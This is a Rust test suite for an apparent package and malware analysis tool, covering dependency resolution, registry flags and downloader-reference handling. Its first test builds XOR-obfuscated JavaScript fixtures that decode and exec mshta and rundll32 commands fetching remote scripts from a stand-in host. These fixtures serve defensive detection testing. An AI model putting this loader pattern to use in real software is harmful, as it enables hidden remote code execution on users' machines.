use super::*;
#[test]
fn compact_archive_keeps_xor_decoded_program_targets_after_serialization() {
    use sha2::Digest;
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("commands.tar");
    let cases = [
        (
            "mshta https://program.fixturetests.net/stage.hta",
            "https://program.fixturetests.net/stage.hta",
            false,
        ),
        (
            r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";document.write();GetObject("script:https://program.fixturetests.net/stage.wsf")"#,
            "https://program.fixturetests.net/stage.wsf",
            true,
        ),
    ];
    let mut archive = tar::Builder::new(std::fs::File::create(&path).unwrap());
    for (i, (command, _, loop_)) in cases.iter().enumerate() {
        let encoded: String = command.bytes().map(|b| format!("{:02x}", b ^ 81)).collect();
        let operation = if *loop_ {
            "const raw=Buffer.from(DATA,'hex');const plain=Buffer.alloc(raw.length);for(let i=0;i<raw.length;i++){plain[i]=raw[i]^KEY;}cp.exec(plain.toString('utf8'));"
        } else {
            "const line=Buffer.from(DATA,'hex').map(b=>b^KEY).toString('utf8');cp.exec(line);"
        };
        let source = format!(
            "const cp=require('child_process');const DATA='{encoded}';const KEY=81;function f(){{{operation}}}"
        );
        let mut header = tar::Header::new_ustar();
        header.set_size(source.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        archive
            .append_data(
                &mut header,
                format!("package/command-{i}.js"),
                source.as_bytes(),
            )
            .unwrap();
    }
    archive.finish().unwrap();
    let mut report = cleave::Engine::empty()
        .with_compact_members(true)
        .analyze_file(&path, &AnalysisOptions::default())
        .unwrap();
    report.finalize();
    let report: AnalysisReport =
        serde_json::from_slice(&serde_json::to_vec(&report).unwrap()).unwrap();
    let groups = collect_references(&report, Path::new("not-on-disk"), CiRefs::Skip);
    let refs: Vec<_> = groups
        .iter()
        .flat_map(|(sha, refs)| {
            refs.iter()
                .filter(|r| r.source == "ast-batch-program")
                .map(move |r| (sha, r))
        })
        .collect();
    assert_eq!(refs.len(), 2);
    for (command, url, _) in cases {
        let sha = crate::digest::hex(&sha2::Sha256::digest(command.as_bytes()));
        let (owner, reference) = refs.iter().find(|(_, r)| locator(r) == url).unwrap();
        assert_eq!(owner.as_str(), sha);
        assert_eq!(reference.kind, RefKind::Dependency);
        assert_eq!(reference.offset, Some(command.find(url).unwrap() as u64));
        assert!(
            report.files.iter().any(|f| f.sha256 == sha
                && f.file_type == "batch"
                && f.path.contains("##hex+xor@"))
        );
    }
}

#[test]
fn real_compact_archive_keeps_glib_stylesheet_import_dependencies() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("theme.tar");
    let source = br#"GLib.file_set_contents(path, "@import url('https://theme.fixturetests.net/style.css');\n" + "/* local */\n");
logger.file_set_contents(path, "@import 'https://theme.fixturetests.net/logger.css';");
GLib.file_set_contents(path, unknown + "@import 'https://theme.fixturetests.net/unknown.css';");
GLib.file_set_contents(path, "status", "@import 'https://theme.fixturetests.net/ignored.css';");
"#;
    let mut archive = tar::Builder::new(std::fs::File::create(&path).unwrap());
    let mut header = tar::Header::new_ustar();
    header.set_size(source.len() as u64);
    header.set_mode(0o644);
    header.set_cksum();
    archive
        .append_data(&mut header, "extension.js", &source[..])
        .unwrap();
    archive.finish().unwrap();
    let mut report = cleave::Engine::empty()
        .with_compact_members(true)
        .analyze_file(&path, &AnalysisOptions::default())
        .unwrap();
    report.finalize();
    // Exercise the retained, serialized archive view, not a separately
    // reparsed source file that would hide compaction regressions.
    let report: AnalysisReport =
        serde_json::from_slice(&serde_json::to_vec(&report).unwrap()).unwrap();
    let groups = collect_references(&report, Path::new("not-on-disk"), CiRefs::Skip);
    let imports: Vec<_> = groups
        .iter()
        .flat_map(|(sha, refs)| {
            refs.iter()
                .filter(|r| r.source == "ast-glib-stylesheet-import")
                .map(move |r| (sha, r))
        })
        .collect();
    assert_eq!(imports.len(), 1);
    assert_eq!(
        locator(imports[0].1),
        "https://theme.fixturetests.net/style.css"
    );
    assert_eq!(imports[0].1.kind, RefKind::Dependency);
    assert_eq!(imports[0].1.offset, Some(0));
    assert!(
        report
            .files
            .iter()
            .any(|f| f.path.ends_with("!!extension.js") && &f.sha256 == imports[0].0)
    );
}

#[test]
fn real_compact_archive_retains_local_identity_entry_points_and_install_hooks() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("fixture.tar");
    let members: [(&str, &[u8]); 3] = [
            ("package-lock.json", br#"{"lockfileVersion":3,"packages":{"node_modules/tool":{"version":"1.0.0"}}}"#),
            ("node_modules/tool/package.json", br#"{"name":"tool","version":"1.0.0","main":"index.js","scripts":{"postinstall":"npm install companion@2.0.0"}}"#),
            ("node_modules/tool/index.js", b"module.exports = 7;\n"),
        ];
    let mut archive = tar::Builder::new(std::fs::File::create(&path).unwrap());
    for (name, bytes) in members {
        let mut header = tar::Header::new_ustar();
        header.set_size(bytes.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        archive.append_data(&mut header, name, bytes).unwrap();
    }
    archive.finish().unwrap();
    let mut supplied = cleave::Engine::empty()
        .with_compact_members(true)
        .analyze_file(&path, &AnalysisOptions::default())
        .unwrap();
    supplied.finalize();
    let groups = collect_references(&supplied, &path, CiRefs::Skip);
    assert!(
        groups
            .iter()
            .flat_map(|(_, refs)| refs)
            .any(|r| locator(r) == "pkg:npm/companion@2.0.0")
    );
    let (source, references) = groups
        .iter()
        .find(|(_, refs)| refs.iter().any(|r| locator(r) == "pkg:npm/tool@1.0.0"))
        .unwrap();
    let dependency = references
        .iter()
        .find(|r| locator(r) == "pkg:npm/tool@1.0.0")
        .unwrap();
    assert!(
        LocalNpmPackages::from_report(&supplied)
            .declared_coverage(&sources(&supplied, source), dependency)
            .is_some()
    );
    let mut pass = session(
        &supplied,
        FetchPolicy {
            deps: true,
            depth: 1,
            ..FetchPolicy::default()
        },
    );
    pass.run(
        &mut supplied,
        vec![(source.clone(), vec![dependency.clone()])],
    );
    let records = pass.finish(&mut supplied).records;
    assert_eq!(records.len(), 1);
    assert!(matches!(records[0].outcome, Outcome::Skipped));
    assert!(
        records[0]
            .coverage
            .iter()
            .any(|fact| matches!(fact, Coverage::Supplied { .. }))
    );
}
fn reference() -> Reference {
    Reference::new(
        RefLocator::Purl("pkg:npm/tool@1.0.0".into()),
        RefKind::Dependency,
        "packages.node_modules/tool",
        "node_modules/tool",
    )
}
fn report(prefix: &str, entry: &str, code: bool) -> AnalysisReport {
    let root = format!("{prefix}/node_modules/tool");
    let mut files = vec![
        serde_json::json!({"id":0,"path":format!("{prefix}/package-lock.json"),"file_type":"package_lock_json","sha256":"source","size":1,"depth":0}),
        serde_json::json!({"id":1,"path":format!("{root}/package.json"),"file_type":"package_json","sha256":"manifest","size":1,"depth":1,
                "filefacts":{"values":{"npm":{"name":"tool","version":"1.0.0"}},"references":[{"locator":{"path":entry},"kind":"local","source":"package.json:main","evidence":entry}]}}),
    ];
    if code {
        files.push(serde_json::json!({"id":2,"path":format!("{root}/index.js"),"file_type":"javascript","sha256":"code","size":1,"depth":1}));
    }
    serde_json::from_value(serde_json::json!({"version":"3","files":files})).unwrap()
}
/// The paths of `report`'s files carrying `sha`, as a hop hands them to the
/// local-package checks.
fn sources<'a>(report: &'a AnalysisReport, sha: &str) -> Vec<&'a str> {
    paths_by_sha(report).remove(sha).unwrap_or_default()
}

fn session(report: &AnalysisReport, policy: FetchPolicy) -> FetchSession {
    session_follow(report, Follow::quiet(policy))
}
fn session_follow(report: &AnalysisReport, follow: Follow<'_>) -> FetchSession {
    static RESOURCES: OnceLock<Resources> = OnceLock::new();
    let resources = RESOURCES.get_or_init(|| Resources {
        net: Box::new(super::offline::Offline),
        cache: super::offline::cache(),
    });
    FetchSession::new(report, &[], resources, follow, None)
}
#[test]
fn a_python_import_settled_at_the_gate_grafts_nothing_but_keeps_severe_claims() {
    // The gate skipped the fetch, so no bytes land: `clean` is the registry
    // node of an ordinary old release, `held` one the registry flags.
    let registry_report = |findings: serde_json::Value| -> AnalysisReport {
        serde_json::from_value(serde_json::json!({"version":"3","files":[
            {"id":0,"path":"candidate.registry.json","depth":0,"file_type":"registry","sha256":"d".repeat(64),"size":100,
             "findings":findings}
        ]}))
        .unwrap()
    };
    let clean = registry_report(serde_json::json!([]));
    let held = registry_report(
        serde_json::json!([{"id":"objectives/test::hostile-registry","crit":"hostile"}]),
    );
    for (sub, flagged) in [(clean, false), (held, true)] {
        let mut importer: AnalysisReport = serde_json::from_value(serde_json::json!({"version":"3","files":[
            {"id":0,"path":"entry.py","depth":0,"file_type":"python","sha256":"a".repeat(64),"size":30}
        ]})).unwrap();
        let group = GroupFetch {
            source_sha: "a".repeat(64),
            registries: vec![Gated {
                reference: Reference::new(
                    RefLocator::Purl("pkg:pypi/scapy".into()),
                    RefKind::Command,
                    "ast-python-import-candidate",
                    "scapy.tools.UTscapy",
                ),
                record: crate::test_registry("pypi", "scapy", "1.0"),
                sources: None,
                provenance: None,
                skip: Some(SkipReason::AgedOut),
            }],
            landed: Vec::new(),
        };
        let analysis = GroupAnalysis {
            registries: vec![Some(sub)],
            payloads: Vec::new(),
        };
        let mut pass = session(&importer, FetchPolicy::parse_follow("references").unwrap());
        let mut next = Vec::new();
        pass.merge_group(&mut importer, group, analysis, &mut next);
        assert_eq!(
            importer.files.len(),
            1,
            "a same-named project's registry record is not a fact about this importer"
        );
        assert!(pass.out.registries.is_empty());
        assert!(next.is_empty());
        if !flagged {
            assert!(
                pass.out.records.is_empty(),
                "an old release nobody flags leaves nothing to review"
            );
            continue;
        }
        let [record] = pass.out.records.as_slice() else {
            panic!("one reviewable edge: {:?}", pass.out.records);
        };
        assert_eq!(record.outcome, Outcome::Skipped, "nothing was fetched");
        assert!(record.content_sha256.is_none());
        assert_eq!(
            record.source_sha256.as_deref(),
            Some("a".repeat(64).as_str())
        );
        assert!(record.coverage.iter().any(|fact| matches!(
            fact,
            Coverage::CandidateFlagged { findings }
                if findings == &["hostile:objectives/test::hostile-registry".to_owned()]
        )));
        assert_eq!(
            fetch_row(record).detail.as_deref(),
            Some("candidate flagged")
        );
        assert_eq!(
            dependency_attention(std::slice::from_ref(record)).flagged_candidates,
            1
        );
    }
}

#[test]
fn unverified_python_candidate_and_registry_do_not_poison_the_importer() {
    let mut importer: AnalysisReport = serde_json::from_value(serde_json::json!({"version":"3","files":[
            {"id":0,"path":"entry.py","depth":0,"file_type":"python","sha256":"a".repeat(64),"size":30}
        ]})).unwrap();
    let unrelated: AnalysisReport = serde_json::from_value(serde_json::json!({"version":"3","files":[
            {"id":0,"path":"candidate.whl","depth":0,"file_type":"whl","sha256":"b".repeat(64),"size":100},
            {"id":1,"path":"candidate.whl!!unrelated/__init__.py","depth":1,"file_type":"python","sha256":"c".repeat(64),"size":20,
             "findings":[{"id":"objectives/test::hostile-candidate","crit":"hostile"}]}
        ]})).unwrap();
    let registry_report: AnalysisReport = serde_json::from_value(serde_json::json!({"version":"3","files":[
            {"id":0,"path":"candidate.registry.json","depth":0,"file_type":"registry","sha256":"d".repeat(64),"size":100,
             "findings":[{"id":"objectives/test::hostile-registry","crit":"hostile"}]}
        ]})).unwrap();
    let reference = Reference::new(
        RefLocator::Purl("pkg:pypi/scapy".into()),
        RefKind::Command,
        "ast-python-import-candidate",
        "scapy.tools.UTscapy",
    );
    let mut record = FetchRecord::terminal("pkg:pypi/scapy@1.0".into(), Outcome::Ok);
    record.kind = RefKind::Command;
    record.content_sha256 = Some("b".repeat(64));
    record.source_sha256 = Some("a".repeat(64));
    let group = GroupFetch {
        source_sha: "a".repeat(64),
        registries: vec![Gated {
            reference: reference.clone(),
            record: crate::test_registry("pypi", "scapy", "1.0"),
            sources: None,
            provenance: None,
            skip: None,
        }],
        landed: vec![Landed {
            reference,
            record,
            standing: Standing::Analyze,
        }],
    };
    let analysis = GroupAnalysis {
        registries: vec![Some(registry_report)],
        payloads: vec![Some(Analyzed {
            content_sha: "b".repeat(64),
            sub: Some(unrelated),
            next_from_bytes: Vec::new(),
            corpus: None,
        })],
    };
    let mut pass = session(&importer, FetchPolicy::parse_follow("references").unwrap());
    let mut next = Vec::new();
    pass.merge_group(&mut importer, group, analysis, &mut next);
    assert_eq!(
        importer.files.len(),
        1,
        "neither unrelated code nor its registry claims are facts about this importer"
    );
    assert!(next.is_empty());
    assert!(pass.out.registries.is_empty());
    assert_eq!(pass.out.records.len(), 1);
    assert!(terminal_fetch_row_visible(&pass.out.records[0]));
    assert!(
        pass.out.records[0]
            .coverage
            .iter()
            .any(|fact| matches!(fact, Coverage::CandidateFlagged { findings } if findings.iter().any(|f| f == "hostile:objectives/test::hostile-candidate")))
    );
    assert!(
        pass.out.records[0]
            .coverage
            .iter()
            .any(|fact| matches!(fact, Coverage::CandidateFlagged { findings } if findings.iter().any(|f| f == "hostile:objectives/test::hostile-registry")))
    );
    assert!(pass.out.records[0].coverage.iter().any(
        |fact| matches!(fact, Coverage::CandidateFlagged { findings } if findings.len() == 2)
    ));
    assert_eq!(
        fetch_row(&pass.out.records[0]).detail.as_deref(),
        Some("candidate flagged")
    );
    assert_eq!(
        dependency_attention(&pass.out.records).flagged_candidates,
        1
    );
}

#[test]
fn local_matching_requires_exact_identity_version_and_code() {
    let supplied = report("bundle", "./index.js", true);
    let local = LocalNpmPackages::from_report(&supplied);
    assert_eq!(
        local
            .declared_coverage(&sources(&supplied, "source"), &reference())
            .as_deref(),
        Some("bundle/node_modules/tool")
    );
    for purl in [
        "pkg:npm/tool@2.0.0",
        "pkg:npm/tool",
        "pkg:npm/other@1.0.0",
        "pkg:pypi/tool@1.0.0",
    ] {
        let mut r = reference();
        r.locator = RefLocator::Purl(purl.into());
        assert!(
            local
                .declared_coverage(&sources(&supplied, "source"), &r)
                .is_none(),
            "{purl}"
        );
    }
    for (entry, code) in [
        ("./index.js", false),
        ("../index.js", true),
        ("./missing.js", true),
    ] {
        let supplied = report("bundle", entry, code);
        assert!(
            LocalNpmPackages::from_report(&supplied)
                .declared_coverage(&sources(&supplied, "source"), &reference())
                .is_none()
        );
    }
}
#[test]
fn local_matching_never_borrows_sibling_or_shadowed_installations() {
    let mut supplied = report("bundle/other", "index.js", true);
    supplied.files[0].path = "bundle/app/package-lock.json".into();
    assert!(
        LocalNpmPackages::from_report(&supplied)
            .declared_coverage(&sources(&supplied, "source"), &reference())
            .is_none()
    );
    supplied = report("bundle", "index.js", true);
    supplied.files[0].path = "bundle/app/package.json".into();
    let shadow: cleave::types::FileAnalysis = serde_json::from_value(serde_json::json!({"id":3,"path":"bundle/app/node_modules/tool/package.json","file_type":"package_json","sha256":"shadow","size":1,"depth":1})).unwrap();
    supplied.files.push(shadow);
    assert!(
        LocalNpmPackages::from_report(&supplied)
            .declared_coverage(&sources(&supplied, "source"), &reference())
            .is_none()
    );
}
#[test]
fn archive_root_installation_resolves_without_crossing_archive_boundary() {
    let mut supplied = report("placeholder", "index.js", true);
    for file in &mut supplied.files {
        file.path = file.path.replace("placeholder/", "bundle.tar!!");
    }
    assert_eq!(
        LocalNpmPackages::from_report(&supplied)
            .declared_coverage(&sources(&supplied, "source"), &reference())
            .as_deref(),
        Some("bundle.tar!!node_modules/tool")
    );
    supplied.files[0].path = "other.tar!!package-lock.json".into();
    assert!(
        LocalNpmPackages::from_report(&supplied)
            .declared_coverage(&sources(&supplied, "source"), &reference())
            .is_none()
    );
}
#[test]
fn local_matching_respects_alias_install_paths_and_incomplete_code() {
    let mut supplied = report("archive.tar!!bundle", "index.js", true);
    supplied.files[1].path = supplied.files[1]
        .path
        .replace("node_modules/tool", "node_modules/alias");
    supplied.files[2].path = supplied.files[2]
        .path
        .replace("node_modules/tool", "node_modules/alias");
    let mut r = reference();
    r.context = Some(filefacts::DependencyContext {
        scope: filefacts::DependencyScope::Runtime,
        optional: false,
        has_install_script: false,
        installed_path: Some("node_modules/alias".into()),
    });
    assert!(
        LocalNpmPackages::from_report(&supplied)
            .declared_coverage(&sources(&supplied, "source"), &r)
            .is_some()
    );
    supplied.files[2]
        .analysis_gaps
        .record(cleave::types::AnalysisGap::SourceParseIncomplete);
    assert!(
        LocalNpmPackages::from_report(&supplied)
            .declared_coverage(&sources(&supplied, "source"), &r)
            .is_none()
    );
}
#[test]
fn supplied_unpinned_code_is_recorded_without_claiming_integrity() {
    let mut supplied = report("bundle", "index.js", true);
    let mut pass = session(
        &supplied,
        FetchPolicy {
            deps: true,
            depth: 1,
            ..FetchPolicy::default()
        },
    );
    pass.run(&mut supplied, vec![("source".into(), vec![reference()])]);
    let records = pass.finish(&mut supplied).records;
    assert_eq!(records.len(), 1);
    assert!(matches!(records[0].outcome, Outcome::Skipped));
    // Unpinned code makes no integrity claim either way.
    assert!(!records[0].coverage.iter().any(|fact| matches!(
        fact,
        Coverage::Supplied {
            pin_verified: Some(_),
            ..
        }
    )));
    assert!(records[0].content_sha256.is_none());
    assert!(
        records[0]
            .coverage
            .iter()
            .any(|fact| matches!(fact, Coverage::Supplied { .. }))
    );
}
#[test]
fn development_scope_does_not_outrank_runtime_unless_it_executes_hooks() {
    let runtime = reference();
    let mut dev = reference();
    dev.context = Some(filefacts::DependencyContext {
        scope: filefacts::DependencyScope::Development,
        optional: false,
        has_install_script: false,
        installed_path: None,
    });
    assert!(dependency_execution_priority(&runtime) < dependency_execution_priority(&dev));
    dev.context.as_mut().unwrap().has_install_script = true;
    assert!(dependency_execution_priority(&dev) < dependency_execution_priority(&runtime));
}
#[test]
fn timeout_defers_unvisited_references() {
    let mut supplied = report("bundle", "index.js", true);
    let mut r = reference();
    r.pinned_hash = Some(filefacts::PinnedHash {
        algo: filefacts::HashAlgo::Sha512,
        value: "PIN".into(),
    });
    let mut pass = session(
        &supplied,
        FetchPolicy {
            deps: true,
            ..FetchPolicy::default()
        },
    );
    pass.deadline.at = Some(Instant::now());
    pass.run(&mut supplied, vec![("source".into(), vec![r])]);
    assert!(
        pass.out.records[0].coverage.iter().any(
            |fact| matches!(fact, Coverage::Pending { reason, .. } if reason == "fetch timeout")
        )
    );
}
#[test]
fn conflicting_pins_have_distinct_fetch_work_keys() {
    let mut first = reference();
    first.pinned_hash = Some(filefacts::PinnedHash {
        algo: filefacts::HashAlgo::Sha512,
        value: "ONE".into(),
    });
    let mut second = first.clone();
    second.pinned_hash.as_mut().unwrap().value = "TWO".into();
    assert_ne!(fetch_work_key(&first), fetch_work_key(&second));
}

/// A captured Yarn workspace (`app` depends on the local `server`), its
/// report, and the `app` manifest's reference to `pkg:npm/server@0.0.0`.
fn yarn_workspace_fixture() -> (tempfile::TempDir, AnalysisReport, String, Reference) {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("workspace.tar");
    let members: [(&str, &[u8]); 5] = [
        (
            "package.json",
            br#"{"private":true,"workspaces":["app","server"]}"#,
        ),
        ("yarn.lock", b"# yarn lockfile v1\n"),
        (
            "app/package.json",
            br#"{"name":"app","version":"1.0.0","dependencies":{"server":"0.0.0"}}"#,
        ),
        ("app/index.js", b"require('server');"),
        (
            "server/package.json",
            br#"{"name":"server","version":"0.0.0","main":"index.js"}"#,
        ),
    ];
    let mut archive = tar::Builder::new(std::fs::File::create(&path).unwrap());
    for (name, bytes) in members.into_iter().chain(std::iter::once((
        "server/index.js",
        &b"module.exports = 1;"[..],
    ))) {
        let mut header = tar::Header::new_ustar();
        header.set_size(bytes.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        archive.append_data(&mut header, name, bytes).unwrap();
    }
    archive.finish().unwrap();
    let mut report = cleave::Engine::empty()
        .with_compact_members(true)
        .analyze_file(&path, &AnalysisOptions::default())
        .unwrap();
    report.finalize();
    let report: AnalysisReport =
        serde_json::from_slice(&serde_json::to_vec(&report).unwrap()).unwrap();
    let app = report
        .files
        .iter()
        .find(|f| f.path.ends_with("!!app/package.json"))
        .unwrap();
    let groups = collect_references(&report, &path, CiRefs::Skip);
    let reference = groups
        .iter()
        .filter(|(sha, _)| sha == &app.sha256)
        .flat_map(|(_, refs)| refs)
        .find(|r| locator(r) == "pkg:npm/server@0.0.0")
        .unwrap()
        .clone();
    let app = app.sha256.clone();
    (dir, report, app, reference)
}

#[test]
fn exact_local_yarn_workspace_does_not_resolve_to_registry() {
    let (_dir, report, app_sha, reference) = yarn_workspace_fixture();
    let reference = &reference;
    let local = LocalNpmPackages::from_report(&report);
    assert!(
        local
            .workspace_coverage(&sources(&report, &app_sha), reference)
            .is_some()
    );
    let mut different = reference.clone();
    different.locator = RefLocator::Purl("pkg:npm/server@1.0.0".into());
    assert!(
        local
            .workspace_coverage(&sources(&report, &app_sha), &different)
            .is_none()
    );
    let mut incomplete_report = report;
    let target = incomplete_report
        .files
        .iter()
        .find(|f| f.path.ends_with("!!server/index.js"))
        .unwrap();
    target
        .analysis_gaps
        .record(cleave::types::AnalysisGap::FlowGraphLimited);
    let coverage = LocalNpmPackages::from_report(&incomplete_report)
        .workspace_coverage(&sources(&incomplete_report, &app_sha), reference)
        .unwrap();
    assert!(
        coverage.incomplete,
        "a local package with analysis gaps must remain incomplete"
    );
    let mut pass = session(
        &incomplete_report,
        FetchPolicy::parse_follow("dependencies").unwrap(),
    );
    pass.run(
        &mut incomplete_report,
        vec![(app_sha, vec![reference.clone()])],
    );
    assert!(pass.out.records.iter().any(|record| {
        record
            .coverage
            .iter()
            .any(|c| matches!(c, Coverage::Supplied { .. }))
            && record
                .coverage
                .iter()
                .any(|c| matches!(c, Coverage::Incomplete))
    }));
}

#[test]
fn ambiguous_yarn_workspaces_stay_unresolved() {
    let (_dir, report, app_sha, reference) = yarn_workspace_fixture();
    let reference = &reference;
    let mut no_code = report.clone();
    no_code
        .files
        .retain(|f| !f.path.ends_with("!!server/index.js"));
    assert!(
        LocalNpmPackages::from_report(&no_code)
            .workspace_coverage(&sources(&no_code, &app_sha), reference)
            .is_none()
    );
    let mut no_lock = report.clone();
    no_lock.files.retain(|f| !f.path.ends_with("!!yarn.lock"));
    assert!(
        LocalNpmPackages::from_report(&no_lock)
            .workspace_coverage(&sources(&no_lock, &app_sha), reference)
            .is_none()
    );
    let mut other_manager = report.clone();
    let root = other_manager
        .files
        .iter_mut()
        .find(|f| f.path.ends_with("!!package.json"))
        .unwrap();
    let facts = root.filefacts.as_mut().unwrap();
    let mut values = facts.values.as_json().clone();
    values["packageManager"] = serde_json::json!("npm@10");
    facts.values = values.into();
    assert!(
        LocalNpmPackages::from_report(&other_manager)
            .workspace_coverage(&sources(&other_manager, &app_sha), reference)
            .is_none()
    );
    let mut configured = report.clone();
    let mut config = configured
        .files
        .iter()
        .find(|f| f.path.ends_with("!!yarn.lock"))
        .unwrap()
        .clone();
    config.path = config.path.replace("!!yarn.lock", "!!.yarnrc");
    configured.files.push(config);
    assert!(
        LocalNpmPackages::from_report(&configured)
            .workspace_coverage(&sources(&configured, &app_sha), reference)
            .is_none()
    );
    let mut excluded = report.clone();
    let root = excluded
        .files
        .iter_mut()
        .find(|f| f.path.ends_with("!!package.json"))
        .unwrap();
    let facts = root.filefacts.as_mut().unwrap();
    let mut values = facts.values.as_json().clone();
    values["workspaces"] = serde_json::json!(["app", "server", "!server"]);
    facts.values = values.into();
    assert!(
        LocalNpmPackages::from_report(&excluded)
            .workspace_coverage(&sources(&excluded, &app_sha), reference)
            .is_none()
    );
    let mut shadowed = report.clone();
    let mut installed = shadowed
        .files
        .iter()
        .find(|f| f.path.ends_with("!!server/package.json"))
        .unwrap()
        .clone();
    installed.path = installed.path.replace(
        "!!server/package.json",
        "!!app/node_modules/server/package.json",
    );
    shadowed.files.push(installed);
    assert!(
        LocalNpmPackages::from_report(&shadowed)
            .workspace_coverage(&sources(&shadowed, &app_sha), reference)
            .is_none()
    );
    let mut duplicate = report;
    duplicate.files.push(
        duplicate
            .files
            .iter()
            .find(|f| f.path.ends_with("!!server/package.json"))
            .unwrap()
            .clone(),
    );
    assert!(
        LocalNpmPackages::from_report(&duplicate)
            .workspace_coverage(&sources(&duplicate, &app_sha), reference)
            .is_none()
    );
}

#[test]
fn parent_cancellation_stops_reference_work_and_reaches_nested_analysis() {
    use std::sync::{
        Arc,
        atomic::{AtomicBool, Ordering},
    };
    let mut report = report("root", "index.js", true);
    let flag = Arc::new(AtomicBool::new(false));
    let mut follow = Follow::quiet(FetchPolicy::parse_follow("all").unwrap());
    follow.cancellation = Some(&flag);
    let mut session = session_follow(&report, follow);
    assert!(Arc::ptr_eq(
        session.opts.cancellation.as_ref().unwrap(),
        &flag
    ));
    flag.store(true, Ordering::Release);
    session.run(&mut report, vec![("source".to_string(), vec![reference()])]);
    assert!(
        !session.out.records.is_empty(),
        "cancelled work must remain visible as a coverage gap"
    );
    assert!(
        session
            .opts
            .cancellation
            .as_ref()
            .unwrap()
            .load(Ordering::Acquire)
    );
}

/// A downloader call whose argument is no fetchable URL — no real host, or a
/// `${VAR}` template — is skipped without a record. One aimed at a real but
/// boilerplate host is a deliberate exclusion and stays on the record.
#[test]
fn downloader_calls_without_a_valid_url_are_skipped_silently() {
    let report: AnalysisReport = serde_json::from_value(serde_json::json!({"version":"3","files":[
        {"id":0,"path":"root.sh","depth":0,"file_type":"shell","sha256":"a".repeat(64),"size":1}
    ]}))
    .unwrap();
    let mut session = session(&report, FetchPolicy::parse_follow("all").unwrap());
    let fetch = |url: &str| {
        Reference::new(
            RefLocator::Url(url.into()),
            RefKind::UrlFetch,
            "ast-fetch-call",
            "curl",
        )
    };
    let mut dropped = 0;
    let selected = session.select(
        &"a".repeat(64),
        vec![
            fetch("http://file-with-sudo"),
            fetch("https://${HOST}/stage.sh"),
            fetch("not a url"),
            fetch("http://x.example/stage.sh"),
            fetch("https://dot.net/v1/dotnet-install.sh"),
        ],
        &mut dropped,
    );
    assert!(selected.is_empty(), "{selected:?}");
    let recorded: Vec<&str> = session
        .out
        .records
        .iter()
        .map(|r| r.locator.as_str())
        .collect();
    assert_eq!(recorded, ["https://dot.net/v1/dotnet-install.sh"]);
}

/// A stock "your site" domain or a stand-in code-host owner is a registered
/// name somebody can hold, so a URL on one is not fetched but is recorded
/// whatever references it — a downloader or a declared dependency alike.
#[test]
fn stock_placeholder_urls_are_recorded_not_dropped() {
    let report: AnalysisReport = serde_json::from_value(serde_json::json!({"version":"3","files":[
        {"id":0,"path":"root.sh","depth":0,"file_type":"shell","sha256":"a".repeat(64),"size":1}
    ]}))
    .unwrap();
    let mut session = session(&report, FetchPolicy::parse_follow("all").unwrap());
    let refs = vec![
        Reference::new(
            RefLocator::Url("http://website.com/stage.sh".into()),
            RefKind::UrlFetch,
            "ast-fetch-call",
            "curl",
        ),
        Reference::new(
            RefLocator::Url("https://github.com/user/payload.git".into()),
            RefKind::Dependency,
            "package.json",
            "dependencies",
        ),
    ];
    let mut dropped = 0;
    let selected = session.select(&"a".repeat(64), refs, &mut dropped);
    assert!(selected.is_empty(), "{selected:?}");
    let recorded: Vec<&str> = session
        .out
        .records
        .iter()
        .map(|r| r.locator.as_str())
        .collect();
    assert_eq!(
        recorded,
        [
            "http://website.com/stage.sh",
            "https://github.com/user/payload.git"
        ]
    );
}

/// An older pin the newest-version policy does not fetch may be the one
/// actually installed, so it is recorded with the version kept in its place.
#[test]
fn older_pinned_versions_are_recorded_with_the_version_kept() {
    let report: AnalysisReport = serde_json::from_value(serde_json::json!({"version":"3","files":[
        {"id":0,"path":"package-lock.json","depth":0,"file_type":"json","sha256":"a".repeat(64),"size":1}
    ]}))
    .unwrap();
    let mut session = session(&report, FetchPolicy::parse_follow("all").unwrap());
    let dep = |purl: &str| {
        Reference::new(
            RefLocator::Purl(purl.into()),
            RefKind::Dependency,
            "package-lock.json",
            "packages",
        )
    };
    let refs = vec![dep("pkg:npm/foo@2.0.0"), dep("pkg:npm/foo@1.0.0")];
    session.bid_versions(&[("a".repeat(64), refs.clone())]);
    let mut dropped = 0;
    let selected = session.select(&"a".repeat(64), refs, &mut dropped);
    let kept: Vec<&str> = selected.iter().map(locator).collect();
    assert_eq!(kept, ["pkg:npm/foo@2.0.0"]);
    assert_eq!(dropped, 1);
    let [record] = session.out.records.as_slice() else {
        panic!("one record, got {:?}", session.out.records);
    };
    assert_eq!(record.locator, "pkg:npm/foo@1.0.0");
    assert!(
        record
            .coverage
            .iter()
            .any(|c| c.to_string().contains("2.0.0")),
        "{:?}",
        record.coverage
    );
}

/// A follow that cannot start — no HTTP client, no blob cache — still says
/// what it would have followed: every wanted reference comes back recorded
/// as unavailable, never as an artifact with no dependencies.
#[test]
fn a_follow_that_cannot_start_records_every_wanted_reference() {
    let dep = Reference::new(
        RefLocator::Purl("pkg:npm/left-pad@1.3.0".into()),
        RefKind::Dependency,
        "package.json",
        "dependencies",
    );
    let fetch = Reference::new(
        RefLocator::Url("https://dl.example.net/stage.sh".into()),
        RefKind::UrlFetch,
        "ast-fetch-call",
        "curl",
    );
    let worklist = vec![("a".repeat(64), vec![dep, fetch])];
    let policy = FetchPolicy::parse_follow("dependencies").unwrap();
    let outcome = unavailable(&worklist, policy, "blob cache unavailable: read-only");
    let recorded: Vec<&str> = outcome.records.iter().map(|r| r.locator.as_str()).collect();
    assert_eq!(
        recorded,
        ["pkg:npm/left-pad@1.3.0"],
        "only what the policy follows"
    );
    assert!(
        outcome.records[0]
            .coverage
            .iter()
            .any(|c| c.to_string().contains("read-only")),
        "{:?}",
        outcome.records[0].coverage
    );
}
